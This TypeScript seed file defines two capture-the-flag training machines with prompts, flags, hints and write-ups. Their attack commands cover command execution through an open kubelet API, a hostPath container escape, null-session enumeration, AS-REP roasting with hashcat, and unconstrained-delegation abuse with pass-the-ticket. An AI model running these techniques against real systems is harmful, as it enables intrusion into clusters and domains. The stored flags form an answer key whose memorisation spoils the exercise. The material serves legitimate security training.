import type { CtfMachineSeed } from "./types";

/**
 * CTF machines — expansion pack 1 (2 hard boxes, 3 stages each).
 * OS mix: 1 Linux (cloudvine, Kubernetes node) / 1 Windows (ironforge, AD forest).
 * Every stage prompt embeds the data needed to derive that stage's flag
 * (nmap banners, kubelet output, rpcclient rows, hashcat lines, AD attributes).
 */
export const CTF_MACHINES_EXTRA: CtfMachineSeed[] = [
  // ----------------------------------------------------------- CLOUDVINE ---
  {
    slug: "cloudvine",
    name: "Cloudvine",
    difficulty: "hard",
    points: 425,
    os: "Linux",
    brief:
      "A single-node Kubernetes cluster that runs a boutique winery's club storefront. The node's kubelet trusts strangers, one pod mounts more than it should, and the cluster's master credentials never left the disk. Three flags, one vine.",
    attackPath:
      "Recon is done for you: 10.10.10.61 answers on 22, 10250 and 10255 — a kubelet API and its read-only sibling, both unauthenticated. The engagement notes call the box \"the vineyard's one-node cluster\"; nobody at the winery knows what a kubelet is.",
    stages: [
      {
        stage: 1,
        name: "The Open Gate",
        prompt:
          "Your sweep of the winery's node came back with a port that should never face the internet:\n\nNmap scan report for 10.10.10.61\nPORT      STATE SERVICE VERSION\n22/tcp    open  ssh     OpenSSH 8.9p1 Ubuntu\n10250/tcp open  ssl/kubelet\n10255/tcp open  http    kubelet read-only port\n\nThe engagement notes recovered the kubelet's arguments: --anonymous-auth=true --authorization-mode=AlwaysAllow. That combination turns the kubelet API into remote execution for anyone who can reach the port — no client certificate, no service account, nothing. You list the pods, then run a command inside one:\n\n$ curl -sk https://10.10.10.61:10250/pods\n{\"kind\":\"PodList\",\"items\":[\n  {\"metadata\":{\"name\":\"club-storefront-6d4c9f8b7-x2lm\",\"namespace\":\"cellar\"}},\n  {\"metadata\":{\"name\":\"harvest-db-0\",\"namespace\":\"cellar\"}},\n  {\"metadata\":{\"name\":\"kube-proxy-cloudvine-node-1\",\"namespace\":\"kube-system\"}}]}\n\n$ curl -sk -XPOST https://10.10.10.61:10250/run/cellar/club-storefront-6d4c9f8b7-x2lm/storefront --data 'cmd=cat /etc/storefront/api.env'\nCLUB_API_KEY=pr3ss_p4d_4cc3ss\n\nCode execution inside the storefront pod is your foothold on the box. Wrap the API key value in flag{} and take the stage.",
        flag: "flag{pr3ss_p4d_4cc3ss}",
        hint:
          "The kubelet was told to trust everyone: /pods lists the pods and the legacy /run/<namespace>/<pod>/<container> endpoint executes a command in any of them; the key you just read inside the pod is the flag.",
      },
      {
        stage: 2,
        name: "Root Below",
        prompt:
          "You are root inside the storefront container, which is nobody's idea of node access — but the pod spec you already downloaded explains why this pod was the wrong one to leave lying around:\n\n$ curl -sk https://10.10.10.61:10250/pods | jq '.items[] | select(.metadata.name | startswith(\"club-storefront\")) | .spec.volumes'\n[\n  {\n    \"name\": \"host-root\",\n    \"hostPath\": {\"path\": \"/\", \"type\": \"Directory\"}\n  }\n]\n\n$ mount | grep host-root\n/dev/sda1 on /host type ext4 (rw,relatime)\n\nThe node's entire filesystem is mounted at /host — read and write, from inside the container, with your container root mapped straight onto the node's. Walk out through the mount and take the node's own credential:\n\n$ cat /host/etc/cloudvine/node.env\nOVERSEER_KEY=c3ll4r_k33p3r\n\nThe node key is the stage flag — wrap it in flag{}.",
        flag: "flag{c3ll4r_k33p3r}",
        hint:
          "A hostPath volume with path / is a standing escape hatch: the mount table says /host is the node's own root disk, so the node's config files read like local ones; the overseer key is sitting in /host/etc/cloudvine/node.env.",
      },
      {
        stage: 3,
        name: "The Masters' Table",
        prompt:
          "Node root in hand, the last door is the cluster itself. This node is the cluster's only control-plane member — the intern built it with kubeadm on a Friday — and the administrator's kubeconfig never left the disk:\n\n$ cat /host/etc/kubernetes/admin.conf\napiVersion: v1\nkind: Config\ncurrent-context: kubernetes-admin@cloudvine\nclusters: [...]\nusers:\n- name: kubernetes-admin\n  user:\n    client-certificate-data: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUQ2VENDQX...\n    client-key-data: LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQo...\n\n$ openssl x509 -in admin.crt -noout -subject\nsubject=O = system:masters, CN = kubernetes-admin\n\nThat client certificate carries an Organization, and the API server maps it straight onto a built-in group whose members are wired past RBAC entirely — no authorization check in the cluster ever applies to them, in any namespace, forever. The name of that group is the root flag. Wrap it in flag{}, underscore for the colon.",
        flag: "flag{system_masters}",
        hint:
          "kubeadm's admin client certificate authenticates by group membership: the O= field on the cert maps to the group that short-circuits every RBAC check; swap the colon for an underscore and wrap it.",
      },
    ],
    writeup:
      "Stage one: the kubelet on 10250 was left with --anonymous-auth=true and --authorization-mode=AlwaysAllow, so curl reaches the API with no credentials at all — /pods lists every pod on the node and the legacy /run/cellar/club-storefront-6d4c9f8b7-x2lm/storefront endpoint executes cat /etc/storefront/api.env inside the storefront container, returning CLUB_API_KEY=pr3ss_p4d_4cc3ss and the foothold flag flag{pr3ss_p4d_4cc3ss}. Stage two: the storefront pod's spec carries a hostPath volume with path / type Directory, mounted at /host with read-write permissions — the container boundary was a courtesy, so cat /host/etc/cloudvine/node.env reads OVERSEER_KEY=c3ll4r_k33p3r straight off the node disk and the escape flag is flag{c3ll4r_k33p3r}. Stage three: the node is the cluster's single control-plane member, so kubeadm's /etc/kubernetes/admin.conf is still on it; its client certificate decodes to Subject O = system:masters, CN = kubernetes-admin, and every member of the system:masters group bypasses RBAC authorization entirely, which makes the cluster flag flag{system_masters}. Cloudvine is the misconfigured-cluster pattern end to end: an open kubelet buys the pod, a hostPath / buys the node, and the admin kubeconfig buys the cluster — three flags, three trust boundaries nobody configured.",
  },

  // ----------------------------------------------------------- IRONFORGE ---
  {
    slug: "ironforge",
    name: "Ironforge",
    difficulty: "hard",
    points: 450,
    os: "Windows",
    brief:
      "A Windows member server in a two-host forest: one DC, one forge, built in an afternoon and never health-checked. Null sessions, a lazy vendor service account, and a delegation flag nobody has read since the domain was planted.",
    attackPath:
      "Recon is done for you: the member server at 10.10.10.77 answers on 135, 139, 445 and 5985, and the DC behind it — forge-dc.ironforge.trainlab.example at 10.10.10.78 — answers on 53, 88, 135, 389 and 445. The engagement notes say the forest \"has never once been scanned by its owners\".",
    stages: [
      {
        stage: 1,
        name: "Cold Iron",
        prompt:
          "The forest is ironforge.trainlab.example, and its perimeter is a decade out of date: the DC still accepts SMB null sessions, the anonymous handshake that lets anyone with an empty username enumerate the domain over RPC:\n\n$ rpcclient -U \"\" -N 10.10.10.78\nrpcclient $> enumdomusers\nuser:[forgeadmin] rid:[0x1f4]\nuser:[smith] rid:[0x450]\nuser:[svc-forge] rid:[0x451]\nuser:[krbtgt] rid:[0x1f6]\n\nrpcclient $> querydispinfo\nindex: 0x1f4 RID: 0x1f4 acb: 0x00000210 Account: forgeadmin  Desc: Built-in box admin\nindex: 0x450 RID: 0x450 acb: 0x00000211 Account: smith        Desc: Line worker (day shift)\nindex: 0x451 RID: 0x451 acb: 0x00000210 Account: svc-forge     Desc: Line monitor service — WinRM acct (vendor build 4.1; preauth disabled per vendor KB 2291)\nindex: 0x1f6 RID: 0x1f6 acb: 0x00000215 Account: krbtgt        Desc: Key Distribution Center Service Account\n\nOne description just confessed a Kerberos misconfiguration that hands you crackable material without ever guessing a password. That account is your roast target and the stage flag — wrap its name in flag{}, underscore for the hyphen.",
        flag: "flag{svc_forge}",
        hint:
          "querydispinfo's description column says \"preauth disabled\" on the line-monitoring WinRM account; an account with Kerberos pre-auth off hands its AS-REP to anyone who asks, so that account name (hyphen to underscore) is the flag.",
      },
      {
        stage: 2,
        name: "The Anvil",
        prompt:
          "You roast the account the description gave away, straight against the DC:\n\n$ GetNPUsers.py ironforge.trainlab.example/ -no-pass -usersfile users.txt -dc-ip 10.10.10.78\n[-] User forgeadmin doesn't have UF_DONT_REQUIRE_PREAUTH set\n[-] User smith doesn't have UF_DONT_REQUIRE_PREAUTH set\n[+] $krb5asrep$23$svc-forge@IRONFORGE:9f2ca41d77e0b6...8be07\n\n$ hashcat -m 18200 asrep.hash rockyou.txt --show\n$krb5asrep$23$svc-forge@IRONFORGE:anv1lf1r3\n\nThe crack lands a plaintext that works twice: svc-forge is the account the line-monitoring stack runs under, and it sits in Remote Management Users — the same word that opened the roast opens WinRM at 10.10.10.77:5985. The cracked password is the stage flag — wrap it in flag{}.",
        flag: "flag{anv1lf1r3}",
        hint:
          "hashcat --show prints the cracked plaintext after the final colon on the hash line; that word is both the flag and the WinRM credential that lands you on the member server.",
      },
      {
        stage: 3,
        name: "Forge Fire",
        prompt:
          "WinRM lands you on the member server as svc-forge, and the box's own directory record stops you cold — in the best way:\n\nPS C:\\Users\\svc-forge> Get-ADObject -Identity (Get-ADComputer IRONFORGE).DistinguishedName -Properties userAccountControl\n\nuserAccountControl : 528384\n    WORKSTATION_TRUST_ACCOUNT\n    TRUSTED_FOR_DELEGATION   <- unconstrained\n\nTRUSTED_FOR_DELEGATION means unconstrained delegation: any principal that authenticates to this server — the domain controller included — leaves its ticket-granting ticket cached inside this machine's LSASS. The play: coerce the DC into authenticating here with the MS-RPRN Spooler \"printer bug\", export the freshly cached DC ticket (sekurlsa::tickets /export), load it into your own logon session, and walk onto the DC wearing the domain controller's own identity. The final move — loading a stolen ticket into your own session — is the root flag: three words, underscore-joined, wrapped in flag{}.",
        flag: "flag{pass_the_ticket}",
        hint:
          "Replaying an exported Kerberos ticket inside your own logon session is the classic whose name is three words joined by underscores; the printer bug only gets the DC's TGT into your LSASS — the flag is what you do with it next.",
      },
    ],
    writeup:
      "Stage one: the DC still accepts SMB null sessions, so rpcclient with an empty username runs enumdomusers and querydispinfo over anonymous RPC — and svc-forge's description confesses \"preauth disabled per vendor KB 2291\", naming the one account that hands out crackable AS-REP material to anyone who asks; the foothold flag is flag{svc_forge}. Stage two: GetNPUsers confirms only svc-forge has UF_DONT_REQUIRE_PREAUTH set and harvests its $krb5asrep$23$ hash, hashcat -m 18200 cracks it to anv1lf1r3, and because svc-forge sits in Remote Management Users the same word opens WinRM on 10.10.10.77:5985 — the user flag is flag{anv1lf1r3}; a roastable service account is a password that never rotates and never locks. Stage three: the member server's userAccountControl reads 528384, WORKSTATION_TRUST_ACCOUNT plus TRUSTED_FOR_DELEGATION — unconstrained delegation, so the DC's own TGT caches in this machine's LSASS the moment the Spooler bug coerces an authentication; export it with sekurlsa::tickets and load it into your own session, the pass-the-ticket move, and the DC trusts you as itself: the root flag is flag{pass_the_ticket}, and from the DC's machine identity DCSync hands you the forest. Ironforge is the small-forest pattern in three acts: a chatty null session names the target, a lazy vendor account loses its password, and an unaudited delegation flag loses the domain.",
  },
];
